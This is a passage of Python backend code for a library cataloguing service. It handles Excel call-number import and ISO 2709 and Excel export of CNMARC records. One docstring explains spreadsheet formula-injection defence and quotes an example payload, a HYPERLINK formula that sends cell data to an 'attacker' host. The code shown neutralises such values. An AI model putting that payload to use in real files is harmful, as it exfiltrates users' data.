    import os
    import tempfile
    fd, tmp = tempfile.mkstemp(suffix=".xlsx")
    with os.fdopen(fd, "wb") as f:
        f.write(data)
    try:
        try:
            rows, meta = read_delivery_with_meta(tmp, sheet=sheet)
        except ValueError as exc:
            raise HTTPException(400, str(exc)) from exc
        lines = [r.call_no for r in rows if (r.call_no or "").strip()]
        if not lines:
            cols = inspect_delivery(tmp, sheet=sheet)["columns"]
            names = "、".join(c["name"] for c in cols if c["name"]) or "（该表没有表头）"
            raise HTTPException(
                400, f"未找到索书号列，读到的表头：{names}。"
                     "请将该列表头改为「索书号」，或用下方粘贴框逐行粘贴。")
        return _book_no_extract_result(db, library_id, lines, dry_run, meta=meta)
    finally:
        os.unlink(tmp)


export_router = APIRouter(prefix="/export", tags=["import-export"])

class ExportIn(BaseModel):
    ids: list[int] = []
    encoding: str = "gbk"
    # ids 为空时按图书库**整库导出**（前端「导出整个图书库」用）。
    # 两者都给时以 ids 为准；都不给 → 400（不是静默导出一个空文件）。
    library_id: int | None = None
    # 导出格式预设 id（`settings.export_presets`，见 services/settings.py）。
    # ⚠️ **不给就是原样导出标准 CNMARC** —— 不套"默认预设"，否则给某一套设了默认
    # 就会悄悄改掉所有导出方（含 MCP 的 export_iso 工具）。
    preset_id: str | None = None


EXPORT_BATCH_SIZE = 256


def _export_scope(stmt, model, payload, library_name: str):
    """把「导出哪些记录」的条件加到 stmt 上。导出与"有没有排架号"共用同一份口径，
    否则会出现「预检说有、实际导出来是空列」这种对不上的情况。"""
    if payload.ids:
        return stmt.where(model.id.in_(payload.ids))
    if payload.library_id:
        return stmt.where(model.library_id == payload.library_id)
    raise HTTPException(400, f"请提供要导出的记录 id，或指定一个{library_name}")


def _iter_export_records(db: Session, model, payload, library_name: str) -> Iterator:
    """同一 SELECT 快照有界取数，必须在请求会话关闭前完成序列化。

    `shelf_no` 只有图书库记录有（资源库记录是纯书目，没有排架号这个概念），
    所以按模型有没有这个列决定要不要一起取。
    """
    cols = [model.id, model.leader, model.fields]
    if model is RecordORM:
        shelf = (select(HoldingORM.shelf_no)
                 .where(HoldingORM.record_id == RecordORM.id,
                        HoldingORM.shelf_no.isnot(None),
                        HoldingORM.shelf_no != "")
                 .order_by(HoldingORM.id).limit(1)
                 .correlate(RecordORM).scalar_subquery().label("shelf_no"))
        cols.append(shelf)
    stmt = _export_scope(select(*cols).order_by(model.id), model, payload, library_name)
    result = db.execute(stmt.execution_options(yield_per=EXPORT_BATCH_SIZE))
    try:
        yield from result
    finally:
        result.close()


#: 判断"这条记录的 905 里有没有 $c"。和取值时的兜底路径同一口径，
#: 否则会出现「预检说没有、列被丢掉，可实际有值」——那正是要避免的数据丢失。
_SHELF_IN_905 = '$[*] ? (@.tag == "905").sf[*] ? (@[0] == "c")'


def _has_shelf_no(db: Session, model, payload, library_name: str) -> bool:
    """本次导出里是否至少有一条记录带排架号。

    为什么要有这一步：没有排架号的数据（资源库、或没做排架管理的库）不该被塞一列
    空白。有排架号时一并导出。

    判据与取值严格对齐：记录列有值 **或** 905 里有 $c（老记录可能只有后者）。
    """
    if model is RecordORM:
        stmt = (select(HoldingORM.id)
                .join(RecordORM, RecordORM.id == HoldingORM.record_id)
                .where(HoldingORM.shelf_no.isnot(None), HoldingORM.shelf_no != ""))
        if payload.library_id:
            stmt = stmt.where(RecordORM.library_id == payload.library_id)
        if payload.ids:
            stmt = stmt.where(RecordORM.id.in_(payload.ids))
        if db.execute(stmt.limit(1)).first() is not None:
            return True
    stmt = select(literal(1)).select_from(model).where(
        func.jsonb_path_exists(model.fields, literal(_SHELF_IN_905)))
    stmt = _export_scope(stmt, model, payload, library_name)
    return db.execute(stmt.limit(1)).first() is not None


def _export_records(db: Session, payload: "ExportIn") -> Iterator:
    return _iter_export_records(db, RecordORM, payload, "图书库")


def _temporary_export(suffix: str, filename: str, media_type: str, writer) -> FileResponse:
    """先完成序列化才返回响应；失败/发送完毕都清理临时文件。"""
    fd, path = tempfile.mkstemp(suffix=suffix)
    os.close(fd)
    try:
        headers = writer(path)
        headers["Content-Disposition"] = f'attachment; filename="{filename}"'
        return FileResponse(path, media_type=media_type, headers=headers,
                            background=BackgroundTask(os.unlink, path))
    except BaseException:
        os.unlink(path)
        raise


# 标准导出模板列定义
EXPORT_COLUMNS: list[tuple[str, str, str]] = [
    # (列名, 字段tag, 子字段code)
    ("记录控制号", "001", ""),
    ("ISBN", "010", "a"), ("装帧", "010", "b"), ("定价", "010", "d"),
    ("题名", "200", "a"), ("副题名", "200", "e"), ("第一责任者", "200", "f"),
    ("其他责任者", "200", "g"), ("分卷号", "200", "h"), ("分卷名", "200", "i"),
    ("并列题名", "510", "a"), ("丛编名", "225", "a"),
    ("出版地", "210", "a"), ("出版社", "210", "c"), ("出版年", "210", "d"),
    ("版次", "205", "a"), ("页数", "215", "a"), ("图表", "215", "c"),
    ("尺寸", "215", "d"), ("附件", "215", "e"),
    ("语种", "101", "a"), ("分类号", "690", "a"),
    ("著者号", "905", "Z"), ("四角号", "905", "S"),
    ("主题词", "606", "a"), ("提要", "330", "a"),
]


#: 排架号的**伪字段号**：它不是 MARC 子字段，而是记录列（905$c 只是它的投影）。
#: 用一个不可能与真字段冲突的标记，免得和 "905"/"c" 混在一起分不清来源。
SHELF_TAG = "@shelf_no"


def _export_columns(with_shelf: bool) -> list[tuple[str, str, str]]:
    """标准导出列 + （有排架号时）排架号。

    插在「分类号」后面：两者都是找书用的，放一起才顺手。
    """
    if not with_shelf:
        return EXPORT_COLUMNS
    cols = list(EXPORT_COLUMNS)
    at = next(i for i, c in enumerate(cols) if c[0] == "分类号") + 1
    cols.insert(at, ("排架号", SHELF_TAG, ""))
    return cols


@export_router.post("/iso")
@api(module="io")
def export_iso(payload: ExportIn, db: Session = Depends(get_db)):
    """按 id 批量导出 ISO 2709（默认 GBK，下游 ILS 兼容性最好）；
    不给 id 而给 `library_id` 时**整库导出**。

    给了 `preset_id` 时先按该**导出格式预设**补写一份兼容字段（见
    `io/iso.py::apply_export_mapping`）；不给 → 原样导出标准 CNMARC。
    """
    from ..core.marc import record_to_iso
    from ..io.iso import apply_export_mapping
    from ..services import orm_to_record
    from ..services.settings import export_preset_parts

    mapping, const = export_preset_parts(db, payload.preset_id)
    _encoding_or_400(payload.encoding)

    def write(path: str) -> dict:
        count = skipped = mapped = 0
        with open(path, "wb") as out, closing(_export_records(db, payload)) as rows:
            for orm in rows:
                try:
                    rec = orm_to_record(orm)
                    if mapping or const:
                        mapped += len(apply_export_mapping(rec, mapping, const))
                    data = record_to_iso(rec, encoding=payload.encoding)
                except MarcWriteError:
                    skipped += 1
                    continue
                out.write(data)
                count += 1
        headers = {"X-Count": str(count)}
        if skipped:
            headers["X-Skipped"] = str(skipped)
        if mapping or const:
            headers["X-Preset"] = payload.preset_id or ""
            headers["X-Mapped"] = str(mapped)
        return headers

    return _temporary_export(".iso", "records.iso", "application/octet-stream", write)


def _as_text_cell(ws, value):
    """把可能被表格软件当成公式的值钉成**文本单元格**。

    ## 为什么导出也要防注入

    openpyxl 在 `value` 以 `=` `+` `-` `@` 开头时会自动判定为公式
    （`data_type='f'`），不做任何转义。而这些列（题名、第一责任者、提要）的值
    来自 MARC 字段，MARC 的主要来源是**外部套录 / ISO 导入**——不完全受信的
    第三方数据。一条题名写成 `=HYPERLINK("http://attacker/?d="&A1,"点我")` 的
    书目，就足以让馆员在打开导出文件时把整表数据外发，或者触发 DDE 类执行。

    ## 为什么不用「前置单引号」这个常见做法

    前置单引号会把 `'` 变成单元格内容的一部分（实测读回是 `'=1+1`），
    导出文件里能看见一个多余的撇号。这里改为**只把单元格类型钉成字符串**：
    数据一字不改，Excel 打开显示原文，但不会求值。实测 `data_type` 由 `f`
    变为 `s`，值保持 `=1+1`。
    """
    from openpyxl.cell.cell import Cell

    text = "" if value is None else str(value)
    if text[:1] in ("=", "+", "-", "@", "\t", "\r"):
        cell = Cell(ws, row=0, column=1, value=text)
        cell.data_type = "s"          # 覆盖 openpyxl 的公式判定
        return cell
    return text


def _write_export_excel(path: str, records: Iterator, title: str,
                        *, with_shelf: bool = False) -> dict:
    import openpyxl
    from ..services import orm_to_record

    columns = _export_columns(with_shelf)
    wb = openpyxl.Workbook(write_only=True)
    ws = wb.create_sheet(title)
    count = 0
    try:
        ws.append([c[0] for c in columns])
        with closing(records) as rows:
            for orm in rows:
                rec = orm_to_record(orm)
                row = []
                for _name, tag, code in columns:
                    if tag == "001":
                        row.append(rec.control_value("001") or "")
                    elif tag == "606":
                        row.append("；".join(rec.all_values(tag, code)))
                    elif tag == SHELF_TAG:
                        # 记录列是权威值；905$c 是建馆藏时按它重建出来的，
                        # 老记录/无馆藏的记录可能只有一边有值，所以兜底读一次。
                        row.append(getattr(orm, "shelf_no", None)
                                   or rec.first_value("905", "c") or "")
                    else:
                        row.append(rec.first_value(tag, code) or "")
                ws.append([_as_text_cell(ws, v) for v in row])
                count += 1
        wb.save(path)
        return {"X-Count": str(count)}
    finally:
        # openpyxl write_only 的工作表 XML 也落临时文件；save 前异常时需一并清理。
        try:
            if not ws.closed:
                ws.close()
        finally:
            writer = ws._writer
            if writer is not None and os.path.exists(writer.out):
                writer.cleanup()
            wb.close()


@export_router.post("/excel")
@api(module="io")
def export_excel(payload: ExportIn, db: Session = Depends(get_db)):
    """按 id 批量导出标准 Excel 模板（列定义见）；
    不给 id 而给 `library_id` 时**整库导出**。"""
    return _temporary_export(
        ".xlsx", "records.xlsx",
        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
        lambda path: _write_export_excel(
            path, _export_records(db, payload), "书目",
            with_shelf=_has_shelf_no(db, RecordORM, payload, "图书库")))


class ResourceExportIn(BaseModel):
    ids: list[int] = []
    encoding: str = "gbk"
    # ids 为空时按资源库**整库导出**；都不给 → 400（不静默导空文件）。
    library_id: int | None = None


def _export_resource_records(db: Session, payload: "ResourceExportIn") -> Iterator:
    from ..models import ResourceRecordORM
    return _iter_export_records(db, ResourceRecordORM, payload, "资源库")


@export_router.post("/resource-iso")
@api(module="io")
def export_resource_iso(payload: ResourceExportIn, db: Session = Depends(get_db)):
    """导出**资源库**记录的 ISO 2709（原料原样，便于备份 / 迁移 / 换个库再套录）。

    数据源是资源库记录（含 9xx 私有字段），与图书库导出同一套写法；勾选 `ids` 或给
    `library_id` 整库导出，都不给 → 400。
    """
    from ..core.marc import record_to_iso
    from ..services import orm_to_record

    _encoding_or_400(payload.encoding)

    def write(path: str) -> dict:
        count = skipped = 0
        with open(path, "wb") as out, closing(_export_resource_records(db, payload)) as rows:
            for orm in rows:
                try:
                    data = record_to_iso(orm_to_record(orm), encoding=payload.encoding)
                except MarcWriteError:
                    skipped += 1
                    continue
                out.write(data)
                count += 1
        headers = {"X-Count": str(count)}
        if skipped:
            headers["X-Skipped"] = str(skipped)
        return headers

    return _temporary_export(".iso", "resource-records.iso", "application/octet-stream", write)


@export_router.post("/resource-excel")
@api(module="io")
def export_resource_excel(payload: ResourceExportIn, db: Session = Depends(get_db)):
    """导出**资源库**记录的标准 Excel（列定义同图书库导出，见）。"""
    return _temporary_export(
        ".xlsx", "resource-records.xlsx",
        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
        lambda path: _write_export_excel(
            path, _export_resource_records(db, payload), "资源库书目",
            # 资源库记录是纯书目，没有排架号这一列
            with_shelf=False))
